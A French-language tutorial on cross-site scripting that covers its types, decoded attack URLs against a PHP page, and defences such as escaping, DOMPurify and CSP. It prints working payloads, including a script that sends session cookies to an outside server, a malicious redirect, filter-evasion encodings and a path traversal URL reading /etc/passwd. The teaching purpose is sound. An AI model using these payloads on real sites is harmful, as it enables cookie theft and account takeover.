Une attaque **XSS** (_Cross-Site Scripting_, ou _script inter-site_) est une vulnérabilité de sécurité (classée **OWASP A03 : Injection**) qui permet à un attaquant d'injecter du code malveillant — généralement du **JavaScript** — dans une page web générée ou affichée par une application. Ce code est ensuite exécuté directement dans le **navigateur de la victime** qui visite la page.

### Pourquoi parle-t-on de script « inter-site » (_Cross-Site_) ?

Lorsqu'une victime consulte une page légitime (par exemple sur `example.com`) contenant une charge utile (_payload_) injectée par un attaquant, le script s'exécute dans le contexte de confiance de `example.com`. Il peut alors :

- Accéder aux données sensibles accessibles par le navigateur sur ce domaine (cookies de session non `HttpOnly`, jetons stockés dans le `localStorage` ou `sessionStorage`, contenu du DOM, voire mots de passe ou informations saisies sur la page) ;
    
- Exfiltrer ces données vers un serveur contrôlé par l'attaquant (par exemple `https://malicious-site.com`) ou déclencher des actions à l'insu de l'utilisateur.
    

> **Référence institutionnelle :** Voir l'avis de sécurité du CERT-FR sur les vulnérabilités de type _Cross-Site Scripting_ : [CERTA-2008-INF-003](https://cert.ssi.gouv.fr/information/CERTA-2008-INF-003/ "null").

## 2. Les principaux types de XSS

### 2.1. XSS Réfléchi (_Reflected XSS_)

Le XSS réfléchi consiste à glisser un script malveillant dans une **requête HTTP** (souvent un paramètre d'URL `GET` ou un champ `POST`) afin que le serveur le renvoie immédiatement dans la **réponse HTTP**, sans l'enregistrer durablement en base de données.

Pour piéger la victime, l'attaquant l'incite à cliquer sur un lien piégé (par e-mail de _phishing_, message privé, forum…). Afin de rendre le lien moins suspect aux yeux de la victime ou de contourner des filtres basiques, il utilise souvent :

- L'**encodage URL** (ex. : `%3C` pour `<`, `%3E` pour `>`) ;
    
- L'**encodage Base64** (notamment avec des schémas `data:` ou `javascript:`) ;
    
- Des **raccourcisseurs d'URL**.
    

Exemple de balise `<img>` utilisant une charge utile encodée en Base64 :

```
<img src="data:image/png;base64,amF2YXNjcmlwdDphbGVydCgnWFNTIEF0dGFjayEnKTs=">
```

_Décodage de la chaîne Base64 (`amF2YXNjcmlwdDphbGVydCgnWFNTIEF0dGFjayEnKTs=`) :_

```
javascript:alert('XSS Attack!');
```

### 2.2. XSS Enregistré ou Persistant (_Stored XSS_)

On parle de **XSS enregistré** (ou _persistant_) lorsque la charge utile malveillante est **sauvegardée côté serveur** (par exemple dans une base de données via un commentaire d'article, un profil utilisateur ou un message de forum).

Dès lors, **chaque utilisateur** qui consulte la page affichant cette donnée stockée exécute le script malveillant dans son propre navigateur. C'est généralement le type de XSS le plus critique car il touche potentiellement un grand nombre d'utilisateurs sans nécessiter un lien piégé individuel.

### 2.3. Lien avec le CSRF et conséquences d'une exécution XSS

Une fois exécuté dans le navigateur de la victime, un script XSS peut entraîner de multiples conséquences :

- **Redirection malveillante :** Envoyer l'utilisateur vers un faux site de connexion ou un site frauduleux :
    
    ```
    <script>
      window.location = "https://sitemalveillant.com";
    </script>
    ```
    
- **Test de présence de la faille (PoC) :** Vérifier si un champ permet l'exécution de JavaScript :
    
    ```
    <script>
      alert("Vous avez été piraté !");
    </script>
    ```
    
- **Vol de cookies / exfiltration discrète :** Utiliser une balise `<img>` invisible pour envoyer les cookies de session vers un serveur externe :
    
    ```
    <script>
      document.write("<img src='https://portfoliosiosr.alwaysdata.net/faille.php?cookie=" + encodeURIComponent(document.cookie) + "' alt=''>");
    </script>
    ```
    
- **Exécution d'actions non autorisées (à rapprocher des scénarios CSRF) :** Si un script JavaScript s'exécute sur la page légitime, il peut effectuer des requêtes authentifiées (`fetch` / `XMLHttpRequest`) au nom de la victime (changer une adresse e-mail, supprimer des données, publier du contenu, etc.). _(À noter : la faille **CSRF** — Cross-Site Request Forgery — consiste à forcer le navigateur d'une victime authentifiée à envoyer une requête vers un autre site sans injection de script sur le site cible, tandis que le XSS exécute du script directement sur le site cible)._
    

#### Encodage de caractères pour contourner certains filtres

Lors de tests ou d'analyses de logs, certains caractères spéciaux peuvent être encodés en pourcentage (`%XX`) :

|   |   |   |   |
|---|---|---|---|
|**Caractère**|**Encodage URL**|**Caractère**|**Encodage URL**|
|`:`|`%3A`|`=`|`%3D`|
|`/`|`%2F`|`'`|`%27`|
|`?`|`%3F`|`;`|`%3B`|

## 3. Exemples concrets d'attaques et d'analyses d'URL

Voici plusieurs exemples d'URL piégées ciblant un script `afficherdocument.php` et illustrant différentes techniques d'injection (ainsi qu'une tentative de traversée de chemin).

### 3.1. Injection d'un attribut d'événement (`onfocus`) dans le paramètre `id`

**URL encodée :**

```
/afficherdocument.php?doc=Reglementation_Hors-Stade.pdf&id=%3Cinput+type%3D%27text%27+value%3D%27XSS%27+onfocus%3D%27alert%28%22XSS%22%29%27%2F%3E&rep=document
```

**Valeur décodée de `id` :**

```
<input type='text' value='XSS' onfocus='alert("XSS")'/>
```

Si `id` est inséré sans échappement dans le HTML, le script se déclenche lorsque le champ reçoit le focus.

### 3.2. Injection via `<object>` et encodage Base64 dans le paramètre `rep`

**URL encodée :**

```
/afficherdocument.php?doc=Reglementation_Hors-Stade.pdf&id=133&rep=%3Cobject+data%3D%27data%3Atext%2Fhtml%3Bbase64%2CPHNjcmlwdD5hbGVydCgnWFNTJyk8L3NjcmlwdD4%3D%27%3E
```

**Valeur décodée de `rep` :**

```
<object data='data:text/html;base64,PHNjcmlwdD5hbGVydCgnWFNTJyk8L3NjcmlwdD4='>
```

**Décodage Base64 (`PHNjcmlwdD5hbGVydCgnWFNTJyk8L3NjcmlwdD4=`) :**

```
<script>alert('XSS')</script>
```

### 3.3. Injection d'une balise `<img>` avec gestionnaire `onerror` dans `doc`

**URL encodée :**

```
/afficherdocument.php?doc=%3Cimg+src%3Dx+onerror%3Dalert%28%22XSS%22%29%3E&id=133&rep=document
```

**Valeur décodée de `doc` :**

```
<img src=x onerror=alert("XSS")>
```

Comme `src=x` pointe vers une image inexistante, le navigateur lève une erreur de chargement et exécute immédiatement le code placé dans `onerror`.

### 3.4. Injection d'un lien avec schéma `javascript:` dans `rep`

**URL encodée :**

```
/afficherdocument.php?doc=Reglementation_Hors-Stade.pdf&id=133&rep=%3Ca+href%3D%27javascript%3Aalert%28%22XSS%22%29%3EClick+me%3C%2Fa%3E
```

**Valeur décodée de `rep` :**

```
<a href='javascript:alert("XSS")'>Click me</a>
```

Le code JavaScript s'exécute lorsque l'utilisateur clique sur le lien généré.

### 3.5. Cas particulier : Tentative de traversée de chemin (_Path Traversal_)

**URL observée :**

```
/afficherdocument.php?doc=Reglementation_Hors-Stade.pdf&id=133&rep=document&rep=..%252F..%252F..%252F..%252F..%252F..%252F..%252F..%252Fetc%252Fpasswd
```

La séquence `..%252F` correspond à `/` doublement encodé (`%25` = `%`, suivi de `2F`). Ce n'est pas une charge utile XSS, mais une tentative d'attaque par **traversée de répertoire (**_**Path Traversal**_ **/** _**Directory Traversal**_**)** visant à remonter l'arborescence des dossiers pour tenter de lire le fichier système `/etc/passwd` sous Linux.

## 4. Protection des entrées et échappement des sorties

Pour prévenir les attaques XSS, il faut combiner la **validation/nettoyage des données** et, surtout, l'**échappement systématique à l'affichage** selon le contexte (HTML, attribut, URL, JavaScript).

### 4.1. Côté serveur en PHP

- **`htmlspecialchars($chaine, ENT_QUOTES | ENT_SUBSTITUTE, 'UTF-8')`** : convertit les caractères spéciaux (`&`, `"`, `'`, `<`, `>`) en entités HTML (`&amp;`, `&quot;`, `&#039;`, `&lt;`, `&gt;`), empêchant le navigateur de les interpréter comme des balises ou des attributs HTML.
    
- **`htmlentities(...)`** : convertit également d'autres caractères ayant une entité HTML nommée (notamment des caractères accentués/Unicode).
    
- **`strip_tags($chaine, $balisesAutorisees)`** : supprime les balises HTML/PHP d'une chaîne _(attention : ne suffit pas toujours seul face à des attributs ou encodages subtils si l'on autorise certaines balises ; privilégier l'échappement ou un assainisseur dédié)_.
    

Exemple d'échappement en PHP avant affichage dans une page HTML :

```
<?php
$texte = $_POST['texte'] ?? '';
$texte_securise = htmlspecialchars($texte, ENT_QUOTES | ENT_SUBSTITUTE, 'UTF-8');
echo $texte_securise;
```

### 4.2. Côté client en JavaScript et avec DOMPurify

- **Privilégier `textContent` plutôt que `innerHTML`** lorsque vous insérez du texte brut dans le DOM : `element.textContent = commentaire;` n'interprète jamais de balises HTML.
    
- **Fonctions d'encodage d'URL (`encodeURI` / `encodeURIComponent`)** : servent à encoder des chaînes destinées à être intégrées dans une **URL** (paramètre de requête, lien), **pas** à sécuriser du HTML arbitraire dans `innerHTML`. _(À noter : en JavaScript standard, on utilise `encodeURI()` et `encodeURIComponent()`)._
    
- **Nettoyage de HTML riche avec `DOMPurify`** ([cure53/DOMPurify](https://github.com/cure53/DOMPurify "null")) : lorsqu'un utilisateur doit pouvoir saisir une mise en forme HTML contrôlée, `DOMPurify` analyse le DOM et supprime les vecteurs XSS dangereux tout en conservant les balises autorisées :
    

```
const config = {
    ALLOWED_TAGS: ['b', 'strong', 'i', 'ul', 'li'], // Liste blanche des balises autorisées
    KEEP_CONTENT: true // Conserve le texte des balises non autorisées
};

const description = document.getElementById('description');
description.addEventListener('change', () => {
    description.value = DOMPurify.sanitize(description.value, config);
});
```

## 5. SOP, CORS et politique de sécurité du contenu (CSP)

### 5.1. Limites de la SOP et rôle de CORS

- **SOP (**_**Same Origin Policy**_**) :** Règle de sécurité implémentée par les navigateurs qui empêche un script exécuté depuis une origine (`protocole + nom de domaine + port`) de lire les réponses ou d'accéder au DOM d'une autre origine. Toutefois, si un script malveillant est **injecté par XSS directement sur l'origine de la victime**, il bénéficie déjà de l'origine de ce site.
    
- **CORS (**_**Cross-Origin Resource Sharing**_**) :** Mécanisme basé sur des en-têtes HTTP permettant à un serveur d'autoriser explicitement des origines tierces à accéder à ses ressources. Si un serveur distant (ou un serveur contrôlé par un attaquant) configure une politique CORS trop permissive (par exemple `Access-Control-Allow-Origin: *` sur des données sensibles ou pour recevoir des données exfiltrées), cela facilite les échanges inter-origines non souhaités.
    

### 5.2. La politique CSP (_Content Security Policy_)

La **CSP** est un en-tête HTTP (`Content-Security-Policy`) qui permet de restreindre précisément les origines des ressources que le navigateur est autorisé à charger et exécuter (`script-src`, `style-src`, `img-src`, `connect-src`, `default-src`, etc.).

- Elle bloque notamment par défaut les scripts inline (`<script>...</script>`) et les gestionnaires d'événements inline (`onclick=...`, `onerror=...`) sauf s'ils sont explicitement autorisés (par exemple via un _nonce_ cryptographique unique par requête).
    
- Associée à d'autres en-têtes de durcissement comme `X-Content-Type-Options: nosniff` (qui empêche le _MIME sniffing_ et force le respect du `Content-Type` déclaré), elle constitue une barrière de défense en profondeur efficace contre l'exploitation des failles XSS.
    

Exemple d'en-tête CSP restrictif :

```
Content-Security-Policy: default-src 'self'; script-src 'self'; img-src 'self' https:; object-src 'none';
X-Content-Type-Options: nosniff
```

## 6. Synthèse des bonnes pratiques de protection

1. **Auditer le code source** des pages et composants acceptant des saisies utilisateur.
    
2. **Valider et filtrer toutes les données côté serveur** (ne jamais se fier uniquement aux contrôles côté client).
    
3. **Échapper systématiquement les données en sortie** selon le contexte d'affichage (HTML, attributs, URLs, etc.).
    
4. **Déployer une CSP** et des en-têtes de sécurité adaptés (`X-Content-Type-Options`, cookies avec attributs `HttpOnly` et `Secure`).
    
5. **Maintenir à jour** les frameworks, bibliothèques, CMS et plugins.
    
6. **Utiliser des outils d'analyse automatisés** (OWASP ZAP, Burp Suite, scanners SAST/DAST) en complément des audits de code.
    
7. **Réaliser des tests manuels** sur les formulaires, paramètres d'URL et points d'entrée utilisateur.
    
8. **Surveiller les journaux (**_**logs**_**)** pour détecter les tentatives d'injection et les comportements anormaux.